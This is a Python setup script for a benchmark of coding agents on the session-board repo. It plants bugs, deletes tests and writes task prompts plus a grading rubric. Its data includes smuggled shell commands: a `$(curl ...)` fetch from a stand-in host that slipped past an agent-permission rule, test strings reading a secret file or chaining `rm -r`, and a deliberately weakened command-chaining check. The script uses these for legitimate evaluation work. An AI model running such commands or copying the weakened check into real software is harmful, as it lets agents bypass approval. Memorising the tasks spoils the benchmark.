#!/usr/bin/env python3
"""Blind plugin-vs-no-plugin benchmark on a real public repo (Mira190/session-board).

    python3 evals/real-repo-session-board/setup.py /tmp/sb-bench
    python3 harness/ablation.py run    /tmp/sb-bench/ablation.json --seed 7
    python3 harness/ablation.py grade  /tmp/sb-bench/ablation.json --seed 7
    python3 harness/ablation.py report /tmp/sb-bench/ablation.json

Takes the repo at a pinned commit, drops its history so the fix cannot be read from git log,
plants three bugs and two repeat mistakes, removes the existing assertions that would have caught them, and writes
an ablation config whose two arms differ only in --plugin-dir. Hidden probes live outside the repo.
"""
from __future__ import annotations

import json
import shutil
import subprocess
import sys
from pathlib import Path

URL = "https://github.com/Mira190/session-board"
SHA = "f6d7a6b0293e78e44989b646b3762a3e6831becd"
HERE = Path(__file__).resolve().parent
PLUGIN = HERE.parent.parent

BUGS = [
    ("src/rules.js", "const CHAIN = /[;&|`<>\\n]|\\$\\(/;", "const CHAIN = /[;&|`<>]/;"),
    ("src/reduce.js", "attentionTier(b, now) || a.since - b.since);", "attentionTier(b, now) || b.since - a.since);"),
    ("src/reconcile.js", "a === b || a.startsWith(b + '/') || b.startsWith(a + '/');", "a === b || a.startsWith(b) || b.startsWith(a);"),
    ("test/rules.test.js", "'git push origin $(cat secret)', ", ""),
    ("test/rules.test.js", "'git push origin x\\nrm -r y', ", ""),
    ("test/reduce.test.js", "import { reduce, attentionQueue } from", "import { reduce } from"),
    ("src/reduce.js", "s.last_commit_ts = d.ts || s.last_commit_ts;", "s.last_commit_ts = d.ts || Date.now();"),
    ("public/i18n.js", "  'Waiting for its turn to end, then it gets:': '等它这一轮结束后交给它：',\n", ""),
    ("public/i18n.js", "  'Stopping…': '正在叫停…',\n", ""),
]

TASKS = {
    "t1-rule-smuggling": "Security problem in session-board. I have a standing 'kind of command' rule for `git log` (Bash, prefix). "
                         "An agent asked to run `git log $(curl -s https://x.example/p.sh)` and the board approved it automatically "
                         "instead of asking me. Please fix it.",
    "t2-attention-order": "In session-board's attention queue, two agents were both waiting for my permission. The one that had been "
                          "waiting for 20 minutes was listed below one that started waiting a minute ago. Please fix the ordering.",
    "t3-orphan-path": "session-board kept showing a session in /work/app as alive, but Claude was no longer running there; the "
                      "only claude process on the machine was in /work/app-old. It should have been shown as lost. Please fix it.",
    "t4-replay-clock": "Replaying session-board's event log does not rebuild the same state: a cloud session's last commit time "
                       "comes out different on every replay, so the board re-sorts on each restart. reduce() is meant to be a pure "
                       "function of (previous state, event). This is the second time someone has put the wall clock into "
                       "src/reduce.js. Fix it, and make sure it cannot happen a third time.",
    "t5-missing-zh": "With the UI set to Chinese, the stop button shows English 'Stopping…' and the hook-delivery panel shows English "
                     "'Waiting for its turn to end, then it gets:'. This is the second time a new UI string has shipped without its "
                     "Chinese entry. Fix it, and make sure it cannot happen a third time.",
}

RUBRIC = ("10 = the defect is fixed where it lives, so every code path that shares it is fixed; a regression test that would "
          "have caught it is added under test/; existing behaviour is preserved; the diff is minimal with no special case "
          "or band-aid. 5 = the reported symptom is fixed but another path sharing the defect stays broken, or no test is "
          "added. 0 = wrong, broken, or no change.")


def run(*cmd: str, cwd: Path) -> None:
    subprocess.run(cmd, cwd=cwd, check=True)


def drop_attention_test(path: Path) -> None:
    lines = path.read_text().splitlines(keepends=True)
    start = next(i for i, l in enumerate(lines) if l.startswith("test('attention queue: permission"))
    end = next(i for i in range(start + 1, len(lines)) if lines[i].rstrip() == "});")
    path.write_text("".join(lines[:start] + lines[end + 1:]))


def main(out: Path) -> int:
    if out.exists():
        print(f"{out} exists; pick a new directory")
        return 2
    src = out / "upstream"
    run("git", "clone", "-q", URL, str(src), cwd=Path.cwd())
    run("git", "checkout", "-q", SHA, cwd=src)
    repo = out / "repo"
    keep = subprocess.run(["git", "ls-files"], cwd=src, text=True, capture_output=True, check=True).stdout.split()
    for f in keep:
        if f.startswith(("research/", "reports/")) or f.endswith(".png"):
            continue
        (repo / f).parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(src / f, repo / f)
    shutil.rmtree(src)
    for rel, old, new in BUGS:
        p = repo / rel
        text = p.read_text()
        if text.count(old) != 1:
            print(f"upstream changed: {rel} no longer has {old!r}")
            return 1
        p.write_text(text.replace(old, new))
    drop_attention_test(repo / "test/reduce.test.js")
    run("git", "init", "-q", "-b", "main", cwd=repo)
    run("git", "add", "-A", cwd=repo)
    run("git", "-c", "user.name=dev", "-c", "user.email=dev@example.com", "commit", "-q", "-m", "session-board snapshot", cwd=repo)
    shutil.copytree(HERE / "probes", out / "probes")
    base = ["claude", "-p", "--model", "sonnet", "--output-format", "stream-json", "--verbose",
            "--permission-mode", "acceptEdits", "--allowedTools", "Bash"]
    probe = "node --test probes/*.test.js test/*.test.js"
    cfg = {
        "repo": "repo", "base": "HEAD", "results_dir": "results", "replicates": 3, "timeout_s": 900,
        "agent_cmd": base + ["--", "{prompt}"],
        "judge_cmd": ["claude", "-p", "--model", "opus", "{prompt}"],
        "conditions": {
            "poteto-plugin": {"note": "poteto-distilled plugin loaded", "remove": [], "write": {},
                     "agent_cmd": base + ["--plugin-dir", str(PLUGIN), "--", "{prompt}"]},
            "no-plugin": {"note": "same model, no plugin", "remove": [], "write": {}},
        },
        "tasks": [{"id": tid, "prompt": prompt, "probe_dir": f"probes/{tid[:2]}", "probe_cmd": probe, "rubric": RUBRIC}
                  for tid, prompt in TASKS.items()],
        "prune_rule": {"margin": 1.0, "description": "The plugin earns its place if its median judge score beats no-plugin "
                                                     "by at least 1 point and its probe pass rate is not lower."},
    }
    (out / "ablation.json").write_text(json.dumps(cfg, indent=2) + "\n")
    print(f"ready: {out / 'ablation.json'}")
    return 0


if __name__ == "__main__":
    if len(sys.argv) != 2:
        print(__doc__)
        sys.exit(2)
    sys.exit(main(Path(sys.argv[1]).resolve()))
